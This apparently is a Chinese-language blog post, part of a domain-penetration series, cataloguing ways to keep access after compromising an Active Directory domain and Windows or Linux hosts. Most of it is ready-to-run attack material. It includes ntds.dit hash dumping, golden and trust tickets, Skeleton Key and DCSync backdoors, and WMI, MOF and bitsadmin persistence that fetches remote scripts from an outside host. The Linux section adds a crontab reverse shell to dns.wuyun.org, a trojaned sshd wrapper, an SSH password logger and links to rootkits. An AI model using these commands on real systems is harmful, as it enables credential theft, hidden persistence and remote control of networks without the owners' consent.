---
title: "域渗透 07：权限维持与持久化"
date: 2025-02-10
tags: [域渗透, 内网]
summary: "梳理拿到域控后的权限维持与持久化技巧，覆盖后门账户、域信任关系、活动目录持久化，以及 Windows/Linux 主机的各类后门与启动项。"
cover: assets/covers/12.webp
draft: false
---

## 域控权限维持与活动目录持久化

### 拿到域控权限

dump ntds.dit 文件

```
crackmapexec smb 127.0.0.1 -u <user> -p <password> -d <domain> --ntds

secretsdump.py '<domain>/<user>:<pass>'@<ip>

ntdsutil "ac i ntds" "ifm" "create full c:\temp" q q

secretsdump.py  -ntds ntds_file.dit -system SYSTEM_FILE -hashes lmhash:nthash LOCAL -outputfile ntlm-extract

windows/gather/credentials/domain_hashdump
```

### 后门

```
net group "domain admins" myuser /add /domain

Golden ticket（黄金票据）

Silver Ticket（白银票据）

DSRM 后门：
PowerShell New-ItemProperty “HKLM:\System\CurrentControlSet\Control\Lsa\” -Name “DsrmAdminLogonBehavior” -Value 2 -PropertyType DWORD

Skeleton Key：
mimikatz "privilege::debug" "misc::skeleton" "exit"

自定义 SSP DLL：
mimikatz "privilege::debug" "misc::memssp" "exit"
C:\Windows\System32\kiwissp.log
```

### 域信任关系

#### 子域攻击父域 - SID History版跨域黄金票据

```
Get-NetGroup -Domain <domain> -GroupName "Enterprise Admins" -FullData|select objectsid

mimikatz lsadump::trust

kerberos::golden /user:Administrator /krbtgt:<HASH_KRBTGT> /domain:<domain> /sid:<user_sid> /sids:<RootDomainSID-519> /ptt
```

#### 利用域信任密钥获取目标域的权限 - 信任票据

```
"lsadump::trust /patch"
"lsadump::lsa /patch"

"kerberos::golden /user:Administrator /domain:<domain> /sid:
<domain_SID> /rc4:<trust_key> /service:krbtgt /target:<target_domain> /ticket:
<golden_ticket_path>"
```

#### 攻击其它林

```
利用ptintbug或petipotam漏洞使其它林的DC主动连接到本林的一台无约束委派主机，同时抓取发送过来的TGT，然后即可将它用于dcsync攻击
```

### 活动目录持久性技巧

[https://adsecurity.org/?p=1929](https://adsecurity.org/?p=1929) DS恢复模式密码维护 DSRM密码同步

> Windows Server 2008 需要安装 KB961320 补丁才支持 DSRM 密码同步，Windows Server 2003 不支持 DSRM 密码同步。KB961320：[https://support.microsoft.com/en-us/help/961320/a-feature-is-available-for-windows-server-2008-that-lets-you-synchroni](https://support.microsoft.com/en-us/help/961320/a-feature-is-available-for-windows-server-2008-that-lets-you-synchroni)，可参考：[巧用 DSRM 密码同步将域控权限持久化](http://drops.xmd5.com/static/drops/tips-9297.html)

[DCshadow](https://www.dcshadow.com/)

#### Security Support Provider

简单的理解为SSP就是一个DLL，用来实现身份认证

```
privilege::debug
misc::memssp
```

这样就不需要重启`c:/windows/system32`可看到新生成的文件kiwissp.log

#### SID History

参考链接：[https://adsecurity.org/?p=1772](https://adsecurity.org/?p=1772)
SID历史记录允许另一个帐户的访问被有效地克隆到另一个帐户

```
mimikatz "privilege::debug" "misc::addsid bobafett ADSAdministrator"
```

#### AdminSDHolder＆SDProp

参考链接：[https://adsecurity.org/?p=1906](https://adsecurity.org/?p=1906)
利用AdminSDHolder＆SDProp（重新）获取域管理权限

#### Dcsync后门

向域成员赋予Dcsync权限

```
Powerview.ps1
Add-DomainObjectAcl -TargetIdentity "DC=vulntarget,DC=com" -PrincipalIdentity test1 -Rights DCSync -Verbose
```

在登录了test1域账户的机器上执行Dcsync利用操作

```
mimikatz "lsadump::dcsync /domain:vulntarget.com /all /csv"
```

#### 组策略

[https://adsecurity.org/?p=2716](https://adsecurity.org/?p=2716) [策略对象在持久化及横向渗透中的应用](https://www.anquanke.com/post/id/86531)

#### Hook PasswordChangeNotify

[http://www.vuln.cn/6812](http://www.vuln.cn/6812)

#### Kerberoasting后门

[域渗透-Kerberoasting](https://3gstudent.github.io/%E5%9F%9F%E6%B8%97%E9%80%8F-Kerberoasting)

#### AdminSDHolder

[Backdooring AdminSDHolder for Persistence](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)

#### Delegation

[Unconstrained Domain Persistence](https://shenaniganslabs.io/2019/01/28/Wagging-the-Dog.html#unconstrained-domain-persistence)

证书伪造： [pyForgeCert](https://github.com/Ridter/pyForgeCert)

## Windows与Linux主机权限维持后门

### Windows

#### 密码记录工具

WinlogonHack WinlogonHack 是一款用来劫取远程3389登录密码的工具，在 WinlogonHack 之前有 一个 Gina 木马主要用来截取 Windows 2000下的密码，WinlogonHack 主要用于截 取 Windows XP 以及 Windows 2003 Server。 键盘记录器 安装键盘记录的目地不光是记录本机密码，是记录管理员一切的密码，比如说信箱，WEB 网页密码等等，这样也可以得到管理员的很多信息。 NTPass 获取管理员口令,一般用 gina 方式来,但有些机器上安装了 pcanywhere 等软件，会导致远程登录的时候出现故障，本软件可实现无障碍截取口令。 Linux 下 openssh 后门 重新编译运行的sshd服务，用于记录用户的登陆密码。

#### 常用的存储Payload位置

**WMI** : 存储：

```
$StaticClass = New-Object Management.ManagementClass('root\cimv2', $null,$null)
$StaticClass.Name = 'Win32_Command'
$StaticClass.Put()
$StaticClass.Properties.Add('Command' , $Payload)
$StaticClass.Put()
```

读取:

```
$Payload=([WmiClass] 'Win32_Command').Properties['Command'].Value
```

**包含数字签名的PE文件** 利用文件hash的算法缺陷，向PE文件中隐藏Payload，同时不影响该PE文件的数字签名 **特殊ADS** …

```
type putty.exe > ...:putty.exe
wmic process call create c:\test\ads\...:putty.exe
```

特殊COM文件

```
type putty.exe > \\.\C:\test\ads\COM1:putty.exe
wmic process call create \\.\C:\test\ads\COM1:putty.exe
```

磁盘根目录

```
type putty.exe >C:\:putty.exe
wmic process call create C:\:putty.exe
```

#### Run/RunOnce Keys

用户级

```
HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run
HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\RunOnce
```

管理员

```
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce
HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run
```

#### BootExecute Key

由于smss.exe在Windows子系统加载之前启动，因此会调用配置子系统来加载当前的配置单元，具体注册表键值为：

```
HKLM\SYSTEM\CurrentControlSet\Control\hivelist
HKEY_LOCAL_MACHINE\SYSTEM\ControlSet002\Control\Session Manager
```

#### Userinit Key

WinLogon进程加载的login scripts,具体键值：

```
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon
```

#### Startup Keys

```
HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders
HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\User Shell Folders
```

#### Services

创建服务

```
sc create [ServerName] binPath= BinaryPathName
```

#### Browser Helper Objects

本质上是Internet Explorer启动时加载的DLL模块

```
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\Browser Helper Objects
```

#### AppInit_DLLs

加载User32.dll会加载的DLL

```
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows\AppInit_DLLs
```

#### 文件关联

```
HKEY_LOCAL_MACHINE\Software\Classes
HKEY_CLASSES_ROOT
```

#### bitsadmin

参考链接：[http://www.liuhaihua.cn/archives/357579.html](http://www.liuhaihua.cn/archives/357579.html)```
bitsadmin /create backdoor
bitsadmin /addfile backdoor %comspec% %temp%\cmd.exe
bitsadmin.exe /SetNotifyCmdLine backdoor regsvr32.exe "/u /s /i:https://host.com/calc.sct scrobj.dll"
bitsadmin /Resume backdoor
```

#### mof

参考链接：[https://evi1cg.me/archives/Powershell_MOF_Backdoor.html](https://evi1cg.me/archives/Powershell_MOF_Backdoor.html)```
pragma namespace("\\\\.\\root\\subscription")
instance of __EventFilter as $EventFilter
{
EventNamespace = "Root\\Cimv2";
Name = "filtP1";
Query = "Select * From __InstanceModificationEvent "
"Where TargetInstance Isa \"Win32_LocalTime\" "
"And TargetInstance.Second = 1";
QueryLanguage = "WQL";
};
instance of ActiveScriptEventConsumer as $Consumer
{
Name = "consP1";
ScriptingEngine = "JScript";
ScriptText = "GetObject(\"script:https://host.com/test\")";
};
instance of __FilterToConsumerBinding
{
Consumer = $Consumer;
Filter = $EventFilter;
};
```

管理员执行：

```
mofcomp test.mof
```

#### wmi

参考链接：[https://3gstudent.github.io/Study-Notes-of-WMI-Persistence-using-wmic.exe](https://3gstudent.github.io/Study-Notes-of-WMI-Persistence-using-wmic.exe)
每隔60秒执行一次notepad.exe

```
wmic /NAMESPACE:"\\root\subscription" PATH __EventFilter CREATE Name="BotFilter82", EventNameSpace="root\cimv2",QueryLanguage="WQL", Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"

wmic /NAMESPACE:"\\root\subscription" PATH CommandLineEventConsumer CREATE Name="BotConsumer23", ExecutablePath="C:\Windows\System32\notepad.exe",CommandLineTemplate="C:\Windows\System32\notepad.exe"

wmic /NAMESPACE:"\\root\subscription" PATH __FilterToConsumerBinding CREATE Filter="__EventFilter.Name=\"BotFilter82\"", Consumer="CommandLineEventConsumer.Name=\"BotConsumer23\""
```

#### Userland Persistence With Scheduled Tasks

参考链接：[https://3gstudent.github.io/Userland-registry-hijacking](https://3gstudent.github.io/Userland-registry-hijacking)
劫持计划任务UserTask，在系统启动时加载dll

```
function Invoke-ScheduledTaskComHandlerUserTask
{
[CmdletBinding(SupportsShouldProcess = $True, ConfirmImpact = 'Medium')]
Param (
[Parameter(Mandatory = $True)]
[ValidateNotNullOrEmpty()]
[String]
$Command,

[Switch]
$Force
)
$ScheduledTaskCommandPath = "HKCU:\Software\Classes\CLSID\{58fb76b9-ac85-4e55-ac04-427593b1d060}\InprocServer32"
if ($Force -or ((Get-ItemProperty -Path $ScheduledTaskCommandPath -Name '(default)' -ErrorAction SilentlyContinue) -eq $null)){
New-Item $ScheduledTaskCommandPath -Force |
New-ItemProperty -Name '(Default)' -Value $Command -PropertyType string -Force | Out-Null
}else{
Write-Verbose "Key already exists, consider using -Force"
exit
}

if (Test-Path $ScheduledTaskCommandPath) {
Write-Verbose "Created registry entries to hijack the UserTask"
}else{
Write-Warning "Failed to create registry key, exiting"
exit
}
}
Invoke-ScheduledTaskComHandlerUserTask -Command "C:\test\testmsg.dll" -Verbose
```

#### Netsh

参考链接：[https://3gstudent.github.io/Netsh-persistence](https://3gstudent.github.io/Netsh-persistence)```
netsh add helper c:\test\netshtest.dll
```

后门触发：每次调用netsh

> dll编写:[https://github.com/outflanknl/NetshHelperBeacon](https://github.com/outflanknl/NetshHelperBeacon)

#### Shim

参考链接：[https://3gstudent.github.io/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95%E4%B8%AD%E7%9A%84Application-Compatibility-Shims](https://3gstudent.github.io/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95%E4%B8%AD%E7%9A%84Application-Compatibility-Shims)
常用方式： InjectDll RedirectShortcut RedirectEXE

#### DLL劫持

参考链接：[https://3gstudent.github.io/DLL%E5%8A%AB%E6%8C%81%E6%BC%8F%E6%B4%9E%E8%87%AA%E5%8A%A8%E5%8C%96%E8%AF%86%E5%88%AB%E5%B7%A5%E5%85%B7Rattler%E6%B5%8B%E8%AF%95](https://3gstudent.github.io/DLL%E5%8A%AB%E6%8C%81%E6%BC%8F%E6%B4%9E%E8%87%AA%E5%8A%A8%E5%8C%96%E8%AF%86%E5%88%AB%E5%B7%A5%E5%85%B7Rattler%E6%B5%8B%E8%AF%95)
通过Rattler自动枚举进程，检测是否存在可用dll劫持利用的进程 使用：Procmon半自动测试更精准，常规生成的dll会导致程序执行报错或中断，使用AheadLib配合生成dll劫持利用源码不会影响程序执行

工具：[https://github.com/sensepost/rattler](https://github.com/sensepost/rattler)

工具：[https://github.com/Yonsm/AheadLib](https://github.com/Yonsm/AheadLib)

dll劫持不多说

#### DoubleAgent

参考链接：[https://3gstudent.github.io/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95%E4%B8%AD%E7%9A%84Application-Verifier(DoubleAgent%E5%88%A9%E7%94%A8%E4%BB%8B%E7%BB%8D)](https://3gstudent.github.io/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95%E4%B8%AD%E7%9A%84Application-Verifier(DoubleAgent%E5%88%A9%E7%94%A8%E4%BB%8B%E7%BB%8D))
编写自定义Verifier provider DLL 通过Application Verifier进行安装 注入到目标进程执行payload 每当目标进程启动，均会执行payload，相当于一个自启动的方式 POC : [https://github.com/Cybellum/DoubleAgent](https://github.com/Cybellum/DoubleAgent)

#### waitfor.exe

参考链接：[https://3gstudent.github.io/Use-Waitfor.exe-to-maintain-persistence](https://3gstudent.github.io/Use-Waitfor.exe-to-maintain-persistence)
不支持自启动，但可远程主动激活，后台进程显示为waitfor.exe POC : [https://github.com/3gstudent/Waitfor-Persistence](https://github.com/3gstudent/Waitfor-Persistence)

#### AppDomainManager

参考链接：[https://3gstudent.github.io/Use-AppDomainManager-to-maintain-persistence](https://3gstudent.github.io/Use-AppDomainManager-to-maintain-persistence)
针对.Net程序，通过修改AppDomainManager能够劫持.Net程序的启动过程。如果劫持了系统常见.Net程序如powershell.exe的启动过程，向其添加payload，就能实现一种被动的后门触发机制

#### Office

[劫持Office软件的特定功能](https://3gstudent.github.io/%E5%88%A9%E7%94%A8BDF%E5%90%91DLL%E6%96%87%E4%BB%B6%E6%A4%8D%E5%85%A5%E5%90%8E%E9%97%A8):通过dll劫持,在Office软件执行特定功能时触发后门 [利用VSTO实现的office后门](https://3gstudent.github.io/%E5%88%A9%E7%94%A8VSTO%E5%AE%9E%E7%8E%B0%E7%9A%84office%E5%90%8E%E9%97%A8) [Office加载项](https://github.com/3gstudent/Office-Persistence)

- Word WLL
- Excel XLL
- Excel VBA add-ins
- PowerPoint VBA add-ins

> 参考1 ：[https://3gstudent.github.io/Use-Office-to-maintain-persistence](https://3gstudent.github.io/Use-Office-to-maintain-persistence)

> 参考2 ：[https://3gstudent.github.io/Office-Persistence-on-x64-operating-system](https://3gstudent.github.io/Office-Persistence-on-x64-operating-system)

#### CLR

参考链接：[https://3gstudent.github.io/Use-CLR-to-maintain-persistence](https://3gstudent.github.io/Use-CLR-to-maintain-persistence)
无需管理员权限的后门，并能够劫持所有.Net程序 POC:[https://github.com/3gstudent/CLR-Injection](https://github.com/3gstudent/CLR-Injection)

#### msdtc

参考链接：[https://3gstudent.github.io/Use-msdtc-to-maintain-persistence](https://3gstudent.github.io/Use-msdtc-to-maintain-persistence)
利用MSDTC服务加载dll，实现自启动，并绕过Autoruns对启动项的检测 利用：向 %windir%\system32\目录添加dll并重命名为oci.dll

#### Hijack CAccPropServicesClass and MMDeviceEnumerator

参考链接：[https://3gstudent.github.io/Use-COM-Object-hijacking-to-maintain-persistence-Hijack-CAccPropServicesClass-and-MMDeviceEnumerator](https://3gstudent.github.io/Use-COM-Object-hijacking-to-maintain-persistence-Hijack-CAccPropServicesClass-and-MMDeviceEnumerator)
利用COM组件，不需要重启系统，不需要管理员权限 通过修改注册表实现 POC：[https://github.com/3gstudent/COM-Object-hijacking](https://github.com/3gstudent/COM-Object-hijacking)

#### Hijack explorer.exe

参考链接：[https://3gstudent.github.io/Use-COM-Object-hijacking-to-maintain-persistence-Hijack-explorer.exe](https://3gstudent.github.io/Use-COM-Object-hijacking-to-maintain-persistence-Hijack-explorer.exe)
COM组件劫持，不需要重启系统，不需要管理员权限 通过修改注册表实现

```
HKCU\Software\Classes\CLSID{42aedc87-2188-41fd-b9a3-0c966feabec1}
HKCU\Software\Classes\CLSID{fbeb8a05-beee-4442-804e-409d6c4515e9}
HKCU\Software\Classes\CLSID{b5f8350b-0548-48b1-a6ee-88bd00b4a5e7}
HKCU\Software\Classes\Wow6432Node\CLSID{BCDE0395-E52F-467C-8E3D-C4579291692E}
```

#### Windows FAX DLL Injection

通过DLL劫持，劫持Explorer.exe对`fxsst.dll`的加载 Explorer.exe在启动时会加载`c:\Windows\System32\fxsst.dll`(服务默认开启，用于传真服务)将payload.dll保存在`c:\Windows\fxsst.dll`，能够实现dll劫持，劫持Explorer.exe对`fxsst.dll`的加载

#### 特殊注册表键值

在注册表启动项创建特殊名称的注册表键值，用户正常情况下无法读取(使用Win32 API)，但系统能够执行(使用Native API)。

[《渗透技巧——“隐藏”注册表的创建》](https://3gstudent.github.io/%E6%B8%97%E9%80%8F%E6%8A%80%E5%B7%A7-%E9%9A%90%E8%97%8F-%E6%B3%A8%E5%86%8C%E8%A1%A8%E7%9A%84%E5%88%9B%E5%BB%BA)

[《渗透技巧——“隐藏”注册表的更多测试》](https://3gstudent.github.io/%E6%B8%97%E9%80%8F%E6%8A%80%E5%B7%A7-%E9%9A%90%E8%97%8F-%E6%B3%A8%E5%86%8C%E8%A1%A8%E7%9A%84%E6%9B%B4%E5%A4%9A%E6%B5%8B%E8%AF%95)

#### 快捷方式后门

替换我的电脑快捷方式启动参数 POC : [https://github.com/Ridter/Pentest/blob/master/powershell/MyShell/Backdoor/LNK_backdoor.ps1](https://github.com/Ridter/Pentest/blob/master/powershell/MyShell/Backdoor/LNK_backdoor.ps1)

#### Logon Scripts

参考链接：[https://3gstudent.github.io/Use-Logon-Scripts-to-maintain-persistence](https://3gstudent.github.io/Use-Logon-Scripts-to-maintain-persistence)```
New-ItemProperty "HKCU:\Environment\" UserInitMprLogonScript -value "c:\test\11.bat" -propertyType string | Out-Null
```

### Linux

#### crontab

每60分钟反弹一次shell给dns.wuyun.org的53端口

```
(crontab -l;printf "*/60 * * * * exec 9<> /dev/tcp/dns.wuyun.org/53;exec 0<&9;exec 1>&9 2>&1;/bin/bash --noprofile -i;\rno crontab for `whoami`%100c\n")|crontab -
```

#### 硬链接sshd

```
ln -sf /usr/sbin/sshd /tmp/su; /tmp/su -oPort=2333;
```

链接：ssh `root@192.168.206.142` -p 2333

#### SSH Server wrapper

```
cd /usr/sbin
mv sshd ../bin
echo '#!/usr/bin/perl' >sshd
echo 'exec "/bin/sh" if (getpeername(STDIN) =~ /^..4A/);' >>sshd
echo 'exec {"/usr/bin/sshd"} "/usr/sbin/sshd",@ARGV,' >>sshd
chmod u+x sshd
//不用重启也行
/etc/init.d/sshd restart
socat STDIO TCP4:192.168.206.142:22,sourceport=13377
```

#### SSH keylogger

vim当前用户下的.bashrc文件,末尾添加

```
alias ssh='strace -o /tmp/sshpwd-`date '+%d%h%m%s'`.log -e read,write,connect -s2048 ssh'
```

source .bashrc

#### Cymothoa_进程注入backdoor

```
./cymothoa -p 2270 -s 1 -y 7777
nc -vv ip 7777
```

#### rootkit

- [openssh_rootkit](http://core.ipsecs.com/rootkit/patch-to-hack/0x06-openssh-5.9p1.patch.tar.gz)
- [Kbeast_rootkit](http://core.ipsecs.com/rootkit/kernel-rootkit/ipsecs-kbeast-v1.tar.gz)
- Mafix + Suterusu rootkit

#### Tools

- [Vegile](https://github.com/Screetsec/Vegile)
- [backdoor](https://github.com/icco/backdoor)